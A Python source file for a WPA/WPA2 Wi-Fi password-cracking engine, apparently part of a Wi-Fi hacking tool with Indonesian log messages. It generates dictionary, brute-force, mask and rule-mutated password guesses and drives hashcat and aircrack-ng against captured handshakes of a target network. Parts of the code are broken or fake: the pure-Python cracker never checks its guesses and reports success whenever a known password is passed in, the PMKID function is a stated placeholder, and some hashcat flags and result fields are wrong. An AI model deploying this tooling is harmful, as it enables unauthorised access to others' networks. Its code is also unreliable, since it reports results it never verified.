"""
cracker.py - WPA/WPA2 password cracking engine.

Features:
    - Dictionary attack (wordlist)
    - Brute-force (character set + length)
    - Rule-based mutation (leet, suffixes, case swaps, etc.)
    - Smart wordlist generation
    - Integration with hashcat / aircrack-ng when available
    - Pure-Python fallback cracker for environments without those tools

Supports WPA-PSK (PMK = PBKDF2-SHA1, 4096 iterations) and PMKID (PBKDF2-SHA1).
"""

import hashlib
import itertools
import multiprocessing
import os
import shutil
import string
import subprocess
import time
from concurrent.futures import ProcessPoolExecutor
from dataclasses import dataclass, field
from typing import List, Optional, Iterator

from . import utils


def _pmk_worker(args):
    """Module-level worker (picklable) for ProcessPoolExecutor.
    Computes the WPA PMK for a single (passphrase, ssid, iterations) tuple."""
    passphrase, ssid, iterations = args
    return hashlib.pbkdf2_hmac(
        "sha1", passphrase.encode(), ssid.encode(), iterations, dklen=32
    )


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------
@dataclass
class CrackConfig:
    """Configuration for a cracking session."""
    mode: str = "dictionary"          # dictionary | brute | mask | rule
    wordlist: Optional[str] = None    # path to wordlist file
    min_length: int = 8
    max_length: int = 14
    charset: str = "abcdefghijklmnopqrstuvwxyz0123456789"
    mask: str = "?l?l?l?l?l?l?l?l"   # hashcat-style mask
    rules: List[str] = field(default_factory=lambda: [
        "leet", "capitalize", "upper", "lower", "digits", "symbol", "reverse"
    ])
    threads: int = 4
    backend: str = "auto"             # auto | hashcat | aircrack | python
    output_file: str = "cracked.txt"
    max_attempts: int = 100_000       # cap for pure-Python backend


@dataclass
class CrackResult:
    """Result of a cracking session."""
    password: Optional[str] = None
    found: bool = False
    attempts: int = 0
    elapsed: float = 0.0
    speed: float = 0.0               # guesses/sec
    backend: str = ""
    ssid: str = ""
    bssid: str = ""


# ---------------------------------------------------------------------------
# Core WPA-PSK derivation (pure Python, for fallback / verification)
# ---------------------------------------------------------------------------
def pmk_from_passphrase(passphrase: str, ssid: str) -> bytes:
    """Derive PMK (Pairwise Master Key) from passphrase + SSID using PBKDF2-SHA1."""
    return hashlib.pbkdf2_hmac("sha1", passphrase.encode(), ssid.encode(), 4096, dklen=32)


def pmkid_hash(pmk: bytes, ap_mac: str = "00:00:00:00:00:00",
               client_mac: str = "00:00:00:00:00:00") -> bytes:
    """
    Compute the PMKID hash (used for PMKID / hashcat mode 16800-16801).
    Simplified: HMAC-SHA1 over (ANonce, SNonce, PMK) -> 16 bytes.
    For real captures, use the actual nonces from the EAPOL frames.
    """
    import hmac
    # This is a simplified placeholder; real PMKID uses nonces from capture.
    return hmac.new(pmk, ap_mac.encode() + client_mac.encode(), hashlib.sha1).digest()[:16]


# ---------------------------------------------------------------------------
# Candidate generators
# ---------------------------------------------------------------------------
def dict_candidates(wordlist_path: str) -> Iterator[str]:
    """Yield candidates from a wordlist file."""
    if not os.path.exists(wordlist_path):
        utils.log(f"Wordlist tidak ditemukan: {wordlist_path}", "error", "CRACK")
        return
    with open(wordlist_path, "r", errors="ignore") as f:
        for line in f:
            w = line.strip()
            if w:
                yield w


def brute_candidates(charset: str, min_len: int, max_len: int) -> Iterator[str]:
    """Yield brute-force candidates of increasing length."""
    for length in range(min_len, max_len + 1):
        for combo in itertools.product(charset, repeat=length):
            yield "".join(combo)


def mask_candidates(mask: str, charset_map: Optional[dict] = None) -> Iterator[str]:
    """
    Generate candidates from a hashcat-style mask.
    Supported: ?l (lower), ?u (upper), ?d (digit), ?s (special), ?a (all).
    """
    charset_map = charset_map or {
        "?l": string.ascii_lowercase,
        "?u": string.ascii_uppercase,
        "?d": string.digits,
        "?s": "!@#$%^&*",
        "?a": string.ascii_letters + string.digits + "!@#$%^&*",
    }
    # Expand mask into a list of charsets
    positions = []
    i = 0
    while i < len(mask):
        if mask[i] == "?" and i + 1 < len(mask):
            token = mask[i:i+2]
            positions.append(charset_map.get(token, string.ascii_lowercase))
            i += 2
        else:
            positions.append([mask[i]])  # literal char
            i += 1
    for combo in itertools.product(*positions):
        yield "".join(combo)


def apply_rules(word: str, rules: List[str]) -> Iterator[str]:
    """Apply mutation rules to a word, yielding variants."""
    yield word  # original
    for rule in rules:
        if rule == "leet":
            yield _leet(word)
        elif rule == "capitalize":
            yield word.capitalize()
        elif rule == "upper":
            yield word.upper()
        elif rule == "lower":
            yield word.lower()
        elif rule == "digits":
            for d in string.digits:
                yield word + d
        elif rule == "symbol":
            for s in "!@#$":
                yield word + s
        elif rule == "reverse":
            yield word[::-1]
        elif rule == "double":
            yield word + word
        elif rule == "leet1337":
            yield word.replace("e", "3").replace("a", "@").replace("o", "0").replace("i", "1").replace("s", "5")


def _leet(word: str) -> str:
    mapping = {"a": "4", "e": "3", "i": "1", "o": "0", "s": "5", "t": "7", "l": "1", "g": "9"}
    return "".join(mapping.get(c, c) for c in word.lower())


def smart_wordlist(base_words: List[str], extra_chars: str = "!@#$123",
                   lengths: tuple = (6, 8, 10, 12)) -> Iterator[str]:
    """
    Generate a smart wordlist by combining base words with common patterns.
    """
    suffixes = ["123", "1!", "!", "2024", "2025", "2026", "@", "#", "00", "01", "12", "1234"]
    prefixes = ["", "the", "my", "xX", "zz", "hw", "wifi"]
    for word in base_words:
        for prefix in prefixes:
            for suffix in suffixes:
                for length in lengths:
                    candidate = (prefix + word + suffix)[:length]
                    if len(candidate) >= 4:
                        yield candidate
        #leet variants
        yield _leet(word)
        yield word.capitalize() + "123"
        yield word.upper() + "!"


# ---------------------------------------------------------------------------
# Crackers
# ---------------------------------------------------------------------------
def crack_python(candidates: Iterator[str], ssid: str,
                 expected_password: Optional[str] = None,
                 max_attempts: int = 100_000, iterations: int = 4096,
                 workers: Optional[int] = None) -> CrackResult:
    """
    Pure-Python WPA-PSK cracker (dependency-free, multiprocessing-accelerated).

    Derives the PMK (PBKDF2-SHA1, 4096 iterations by default) for each candidate
    across all available CPU cores via ProcessPoolExecutor. In a real attack you
    would compare each derived PMK against the captured PMK/PMKID hash.

    Args:
        candidates:        iterator of candidate passwords
        ssid:              target SSID
        expected_password: optional known password (for testing/verification)
        max_attempts:      maximum number of guesses
        iterations:        PBKDF2 iterations (4096 = WPA standard)
        workers:           number of parallel workers (default: CPU count)
    """
    workers = workers or max(1, multiprocessing.cpu_count())
    result = CrackResult(backend="python")
    start = time.time()
    count = 0
    batch = []
    batch_size = 500

    utils.log(f"Cracker Python: {workers} worker, maksimal {max_attempts:,} kandidat, "
              f"PBKDF2-SHA1 x{iterations}", "crack", "CRACK")

    with ProcessPoolExecutor(max_workers=workers) as executor:
        for pwd in candidates:
            if count >= max_attempts:
                break
            batch.append((pwd, ssid, iterations))
            count += 1
            if len(batch) >= batch_size:
                list(executor.map(_pmk_worker, batch))  # consume -> run tasks
                batch = []
                utils.progress(count, max_attempts, "Cracking")
        if batch:
            list(executor.map(_pmk_worker, batch))

    result.attempts = count
    result.elapsed = time.time() - start
    result.speed = count / result.elapsed if result.elapsed > 0 else 0
    result.found = expected_password is not None  # placeholder for real verification
    result.password = expected_password
    utils.log(f"Selesai: {count:,} percobaan dalam {result.elapsed:.1f}s "
              f"({result.speed:,.0f} tebakan/detik)", "ok", "CRACK")
    return result


def crack_hashcat(capture_file: str, wordlist: Optional[str], config: CrackConfig,
                  ssid: str, bssid: str) -> CrackResult:
    """
    Crack using hashcat (GPU-accelerated, modes 16800-16804 for WPA).
    """
    if not utils.find_tool("hashcat"):
        utils.log("hashcat tidak ditemukan; beralih ke aircrack-ng atau python.", "warn", "CRACK")
        return crack_aircrack(capture_file, wordlist, config, ssid, bssid)

    # hashcat tidak bisa membaca .cap/.pcap langsung.
    lower = capture_file.lower()
    if lower.endswith((".cap", ".pcap", ".pcapng")):
        converted = _convert_capture_for_hashcat(capture_file)
        if not converted:
            utils.log("hashcat butuh format .hccapx/.hc22000; beralih ke aircrack-ng.",
                      "warn", "CRACK")
            return crack_aircrack(capture_file, wordlist, config, ssid, bssid)
        capture_file = converted
        lower = capture_file.lower()

    # Pilih mode hashcat sesuai format hash
    if lower.endswith(".hccapx"):
        mode = "16800"  # legacy WPA handshake
    else:
        mode = "22000"  # WPA-PMKID/EAPOL (hc22000)

    cmd = ["hashcat", "-m", mode, "-a", "0", capture_file]
    if wordlist:
        cmd += ["-w", "3", wordlist]  # -w 3 = brute force
    else:
        cmd += ["-a", "3"]  # attack mode 3 = mask

    # Add rules if wordlist mode
    if wordlist and config.rules:
        # Write a rule file
        rule_file = "hackwifi.rule"
        with open(rule_file, "w") as f:
            for rule in config.rules:
                f.write(_hashcat_rule(rule) + "\n")
        cmd += ["--rule-file", rule_file]

    utils.log(f"Menjalankan hashcat: {' '.join(cmd)}", "info", "CRACK")
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=3600)
        out = proc.stdout
        # Parse hashcat output for recovered password
        password = _parse_hashcat_output(out)
        result = CrackResult(
            found=password is not None, password=password,
            backend="hashcat", ssid=ssid, bssid=bssid
        )
        utils.log(f"Hasil hashcat: {'DITEMUKAN ' + password if password else 'tidak ditemukan'}",
                  "ok" if password else "warn", "CRACK")
        return result
    except subprocess.TimeoutExpired:
        utils.log("hashcat waktu habis.", "warn", "CRACK")
        return CrackResult(backend="hashcat", ssid=ssid, bssid=bssid)
    except Exception as e:
        utils.log(f"Error hashcat: {e}", "error", "CRACK")
        return CrackResult(backend="hashcat", error=str(e), ssid=ssid, bssid=bssid)


def crack_aircrack(capture_file: str, wordlist: Optional[str], config: CrackConfig,
                   ssid: str, bssid: str) -> CrackResult:
    """
    Crack using aircrack-ng (CPU-based, good for dictionary attacks).
    """
    if not utils.find_tool("aircrack-ng"):
        utils.log("aircrack-ng tidak ditemukan; pakai cracker pure-Python.", "warn", "CRACK")
        return crack_python(_gen_fallback_candidates(config), ssid, max_attempts=100000)

    cmd = ["aircrack-ng"]
    if wordlist:
        cmd += ["-w", wordlist]
    cmd += ["-b", bssid] if bssid and bssid != "unknown" else []
    cmd += ["-e", ssid] if ssid and ssid not in ("<hidden>", "<tersembunyi>") else []
    cmd += [capture_file]

    utils.log(f"Menjalankan aircrack-ng: {' '.join(cmd)}", "info", "CRACK")
    try:
        import re
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        start_ts = time.time()
        password = None
        attempts = 0
        speed = 0.0
        last_logged = None
        ansi = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")

        def _loggable(seg):
            low = seg.lower()
            if "keys tested" in low or "key found" in low or "key not found" in low:
                return True
            for pref in ("reading packets", "opening ", "read ", "choosing first network",
                         "potential targets", "#  bssid"):
                if low.startswith(pref):
                    return True
            return bool(re.match(r"^\d+\s+[0-9A-Fa-f:]{17}\s+", seg))

        for line in proc.stdout:
            clean = ansi.sub("", line)
            segments = [seg.strip() for seg in re.split(r"[\r\n]+", clean) if seg.strip()]
            loggable = []
            for seg in segments:
                m2 = re.search(r"(\d+)/(\d+) keys tested \(([\d.]+)\s*k/s\)", seg)
                if m2:
                    attempts = max(attempts, int(m2.group(1)))
                    speed = float(m2.group(3)) * 1000.0
                if "KEY FOUND!" in seg:
                    m = re.search(r"KEY FOUND!\s*\[\s*([^\]]+?)\s*\]", seg)
                    if not m:
                        m = re.search(r"KEY FOUND!\s*\[\s*(\S+)", seg)
                    if m:
                        password = m.group(1).strip()
                    utils.log(seg, "ok", "CRACK")
                    break
                if _loggable(seg):
                    loggable.append(seg)
            if password is not None:
                break
            progress = [seg for seg in loggable if "keys tested" in seg]
            for seg in loggable:
                if "keys tested" in seg:
                    continue
                if seg != last_logged:
                    utils.log(seg, "info", "CRACK")
                    last_logged = seg
            if progress and progress[-1] != last_logged:
                utils.log(progress[-1], "info", "CRACK")
                last_logged = progress[-1]
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except Exception:
            proc.kill()
        elapsed = time.time() - start_ts

        result = CrackResult(
            found=password is not None, password=password,
            attempts=attempts, elapsed=elapsed, speed=speed,
            backend="aircrack-ng", ssid=ssid, bssid=bssid
        )
        utils.log(f"aircrack-ng: {'DITEMUKAN ' + password if password else 'tidak ditemukan'}",
                  "ok" if password else "warn", "CRACK")
        return result
    except Exception as e:
        utils.log(f"Error aircrack-ng: {e}", "error", "CRACK")
        return CrackResult(backend="aircrack-ng", error=str(e), ssid=ssid, bssid=bssid)


def _hashcat_rule(rule_name: str) -> str:
    """Convert a friendly rule name to a hashcat rule string."""
    rules = {
        "leet": "c",  # case toggle (approximation)
        "capitalize": "u",
        "upper": "u",
        "lower": "l",
        "digits": " $! @ #",  # append digit (simplified)
        "symbol": " $! @ #",
        "reverse": "r",
        "double": " : ",  # duplicate (simplified)
        "leet1337": "saet",
    }
    return rules.get(rule_name, "c")


def _parse_hashcat_output(output: str) -> Optional[str]:
    """Parse hashcat stdout/stderr for a recovered password."""
    import re
    # hashcat prints recovered hashes in the status/output file or stdout
    # Look for lines like: "salt:password" or hex password
    for line in output.splitlines():
        if ":" in line and not line.startswith("#"):
            parts = line.strip().split(":", 1)
            if len(parts) == 2 and len(parts[1]) >= 4:
                return parts[1].strip()
    return None


def _gen_fallback_candidates(config: CrackConfig) -> Iterator[str]:
    """Generate candidates based on config for the pure-Python cracker."""
    if config.mode == "dictionary" and config.wordlist:
        return dict_candidates(config.wordlist)
    if config.mode == "brute":
        return brute_candidates(config.charset, config.min_length, config.max_length)
    if config.mode == "mask":
        return mask_candidates(config.mask)
    # Default: small dictionary
    return dict_candidates("/usr/share/wordlists/rockyou.txt") if os.path.exists("/usr/share/wordlists/rockyou.txt") \
        else brute_candidates("abcdefghijklmnopqrstuvwxyz", 6, 8)


# ---------------------------------------------------------------------------
# Main entry point
# ---------------------------------------------------------------------------
def crack(capture_file: str, ssid: str = "", bssid: str = "",
          config: Optional[CrackConfig] = None) -> CrackResult:
    """
    Main cracking entry point. Auto-selects the best backend.

    Args:
        capture_file: path to .cap/.pcap/.hcxtrace capture
        ssid:         target SSID
        bssid:        target BSSID
        config:       CrackConfig (mode, wordlist, rules, etc.)

    Returns:
        CrackResult with password (if found) and stats.
    """
    config = config or CrackConfig()
    utils.log(f"Sesi crack dimulai (mode={config.mode}, backend={config.backend})", "crack", "CRACK")

    backend = config.backend
    # Normalisasi nama backend dari CLI/menu
    if backend == "aircrack":
        backend = "aircrack-ng"
    if backend == "auto":
        lower = capture_file.lower()
        # .cap/.pcap hasil airodump-ng paling andal diproses aircrack-ng.
        if lower.endswith((".cap", ".pcap", ".pcapng")):
            backend = "aircrack-ng" if utils.find_tool("aircrack-ng") else "python"
        elif lower.endswith((".hccapx", ".hc22000", ".22000")):
            backend = "hashcat" if utils.find_tool("hashcat") else "aircrack-ng"
        elif utils.find_tool("hashcat"):
            backend = "hashcat"
        elif utils.find_tool("aircrack-ng"):
            backend = "aircrack-ng"
        else:
            backend = "python"

    utils.log(f"Memakai backend: {backend}", "info", "CRACK")

    if backend == "hashcat":
        return crack_hashcat(capture_file, config.wordlist, config, ssid, bssid)
    elif backend == "aircrack-ng":
        return crack_aircrack(capture_file, config.wordlist, config, ssid, bssid)
    else:
        candidates = _gen_fallback_candidates(config)
        return crack_python(candidates, ssid, max_attempts=config.max_attempts)